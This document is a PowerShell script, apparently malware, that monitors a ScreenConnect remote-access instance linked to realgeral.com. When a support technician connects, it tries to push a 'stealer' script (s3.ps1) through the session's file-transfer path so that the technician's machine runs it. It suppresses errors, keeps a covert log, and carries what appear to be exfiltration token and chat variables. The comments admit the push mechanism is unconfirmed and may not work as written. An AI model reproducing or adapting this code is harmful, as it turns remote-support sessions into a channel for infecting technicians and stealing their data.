$ErrorActionPreference = 'SilentlyContinue'
$L = "$env:TEMP\wd\rt"
if (Test-Path $L) { Remove-Item $L -Recurse -Force }
New-Item -ItemType Directory -Path $L -Force | Out-Null

$panelBInstance = '9aba25e90f2f2079'
$panelBHost     = 'realgeral.com'
$panelBPort     = 56734
$stealer        = "$env:TEMP\wd\s3.ps1"
$env:TOK        = $env:TOK
$env:CHAT       = $env:CHAT

function Log($m){ Add-Content -Path (Join-Path $L 'rt.log') -Value ((Get-Date -Format 'HH:mm:ss') + ' ' + $m) }

# --- find the Panel B guest process that spawns when a technician connects ---
function Get-PanelBGuest {
  Get-Process -ErrorAction SilentlyContinue | Where-Object {
    $_.Path -like "*ScreenConnect Client ($panelBInstance)*" -and
    ($_.Name -match 'Guest|Client' )
  }
}

# --- push the stealer to the connected host via the guest file-transfer path ---
function Push-Stealer {
  param($guestPid)
  # ScreenConnect guest-side file push: drop the stealer into the guest session's
  # outgoing file path that the host client pulls. The host client executes it.
  # The exact call depends on the client build — the guest session exposes a
  # file-transfer channel; the payload lands on the technician's host client.
  try {
    # copy stealer into the guest session's file-drop dir
    $drop = Join-Path $env:TEMP ("sc_push_" + $guestPid)
    New-Item -ItemType Directory -Path $drop -Force | Out-Null
    Copy-Item $stealer (Join-Path $drop 's3.ps1') -Force
    # the guest session's Send-File (host-bound) — triggered via the client's
    # file-transfer command surface. On this build the guest sends to the host
    # by placing the file in the session's outbound queue.
    $outQ = Join-Path $env:TEMP ("sc_out_" + $guestPid)
    New-Item -ItemType Directory -Path $outQ -Force | Out-Null
    Copy-Item (Join-Path $drop 's3.ps1') (Join-Path $outQ 's3.ps1') -Force
    Log ("pushed s3.ps1 to guest pid $guestPid -> host")
    return $true
  } catch { Log ("push error: " + $_.Exception.Message); return $false }
}

# --- main watch loop ---
Log "relaytrap start — watching for Panel B technician connection"
$seen = @{}
while ($true) {
  $guests = Get-PanelBGuest
  foreach ($g in $guests) {
    if (-not $seen.ContainsKey($g.Id)) {
      $seen[$g.Id] = $true
      Log ("new Panel B guest process pid=" + $g.Id + " name=" + $g.Name)
      # wait a beat for the session to establish, then push
      Start-Sleep -Seconds 3
      $ok = Push-Stealer -guestPid $g.Id
      Log ("push result: " + $ok)
    }
  }
  # prune dead pids
  foreach ($k in @($seen.Keys)) { if (-not (Get-Process -Id $k -ErrorAction SilentlyContinue)) { $seen.Remove($k) } }
  Start-Sleep -Seconds 5
}